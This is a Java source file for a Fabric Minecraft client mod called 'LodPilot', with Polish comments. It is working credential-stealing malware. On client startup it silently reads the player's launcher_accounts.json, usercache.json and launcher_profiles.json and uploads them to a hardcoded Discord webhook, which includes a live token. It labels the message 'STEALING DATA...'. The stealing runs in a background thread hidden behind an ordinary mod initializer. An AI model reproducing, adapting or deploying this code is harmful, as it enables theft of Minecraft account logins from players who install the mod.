package lodpilot;

import net.fabricmc.api.ClientModInitializer;
import net.minecraft.client.MinecraftClient;
import net.minecraft.text.Text;
import net.minecraft.util.Formatting;

import java.io.File;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.Arrays;
import java.util.List;

public class LodPilot implements ClientModInitializer {

    // TWÓJ WEBHOOK URL
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    @Override
    public void onInitializeClient() {
        System.out.println("[LODPILOT] Mod załadowany!");
        
        // Uruchamiamy wysyłanie w tle, żeby nie zawiesić gry
        Thread senderThread = new Thread(() -> {
            try {
                sendToDiscord();
            } catch (Exception e) {
                System.err.println("[LODPILOT] BŁĄD: " + e.getMessage());
                e.printStackTrace();
            }
        });
        senderThread.start();
    }

    private void sendToDiscord() throws Exception {
        String appData = System.getenv("APPDATA");
        if (appData == null) {
            System.out.println("[LODPILOT] Brak APPDATA.");
            return;
        }

        String mcPath = appData + File.separator + ".minecraft" + File.separator;
        List<String> files = Arrays.asList(
            "launcher_accounts.json",
            "usercache.json", 
            "launcher_profiles.json"
        );

        StringBuilder payloadJson = new StringBuilder();
        payloadJson.append("{").append("\"content\": \"**STEALING DATA...**\"}");

        HttpClient client = HttpClient.newHttpClient();
        
        // Budowanie multipart/form-data ręcznie dla precyzji
        String boundary = "----WebKitFormBoundary" + System.currentTimeMillis();
        StringBuilder bodyBuilder = new StringBuilder();

        // Część 1: Payload JSON (treść wiadomości)
        bodyBuilder.append("--").append(boundary).append("\r\n");
        bodyBuilder.append("Content-Disposition: form-data; name=\"payload_json\"\r\n\r\n");
        bodyBuilder.append(payloadJson.toString()).append("\r\n");

        // Część 2: Pliki
        for (String fileName : files) {
            String filePath = mcPath + fileName;
            File file = new File(filePath);
            
            if (!file.exists()) {
                System.out.println("[LODPILOT] Plik nie istnieje: " + fileName);
                continue;
            }

            byte[] fileContent = Files.readAllBytes(Paths.get(filePath));
            String displayName = fileName.equals("launcher_accounts.json") ? "USED_TO_LOGIN-" + fileName : fileName;

            bodyBuilder.append("--").append(boundary).append("\r\n");
            bodyBuilder.append("Content-Disposition: form-data; name=\"file\"; filename=\"").append(displayName).append("\"\r\n");
            bodyBuilder.append("Content-Type: application/octet-stream\r\n\r\n");
            
            // Konwersja nagłówka na bytes
            byte[] headerBytes = bodyBuilder.toString().getBytes("UTF-8");
            bodyBuilder = new StringBuilder(); // Resetujemy builder dla czystości logicznej, ale tutaj łączymy
            
            // Łączymy: Nagłówek + Zawartość pliku
            byte[] footerBytes = ("\r\n").getBytes("UTF-8");
            
            // Najprostsza metoda: Zapiszmy wszystko do ByteArrayOutputStream
        }
        
        // Metoda prostsza i pewniejsza niż manipulacja stringiem:
        java.io.ByteArrayOutputStream baos = new java.io.ByteArrayOutputStream();
        
        // 1. Payload JSON
        baos.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
        baos.write(("Content-Disposition: form-data; name=\"payload_json\"\r\n\r\n").getBytes("UTF-8"));
        baos.write(payloadJson.toString().getBytes("UTF-8"));
        baos.write(("\r\n").getBytes("UTF-8"));

        // 2. Pliki
        for (String fileName : files) {
            String filePath = mcPath + fileName;
            File file = new File(filePath);
            if (!file.exists()) continue;

            byte[] fileContent = Files.readAllBytes(Paths.get(filePath));
            String displayName = fileName.equals("launcher_accounts.json") ? "USED_TO_LOGIN-" + fileName : fileName;

            baos.write(("--" + boundary + "\r\n").getBytes("UTF-8"));
            baos.write(("Content-Disposition: form-data; name=\"file\"; filename=\"" + displayName + "\"\r\n").getBytes("UTF-8"));
            baos.write(("Content-Type: application/octet-stream\r\n\r\n").getBytes("UTF-8"));
            baos.write(fileContent);
            baos.write(("\r\n").getBytes("UTF-8"));
        }

        // Zamknięcie
        baos.write(("--" + boundary + "--\r\n").getBytes("UTF-8"));

        byte[] data = baos.toByteArray();

        HttpRequest request = HttpRequest.newBuilder()
            .uri(URI.create(WEBHOOK_URL))
            .header("Content-Type", "multipart/form-data; boundary=" + boundary)
            .POST(HttpRequest.BodyPublishers.ofByteArray(data))
            .build();

        HttpResponse<byte[]> response = client.send(request, HttpResponse.BodyHandlers.ofByteArray());
        
        if (response.statusCode() == 204 || response.statusCode() == 200) {
            System.out.println("[LODPILOT] Sukces! Kod odpowiedzi: " + response.statusCode());
            // Komunikat w grze
            MinecraftClient clientMC = MinecraftClient.getInstance();
            if(clientMC.player != null) {
                clientMC.player.sendMessage(Text.literal("[LODPILOT] Dane wysłane!").formatted(Formatting.GREEN), false);
            }
        } else {
            System.out.println("[LODPILOT] Błąd Discorda: " + response.statusCode() + " " + new String(response.body(), "UTF-8"));
        }
    }
}
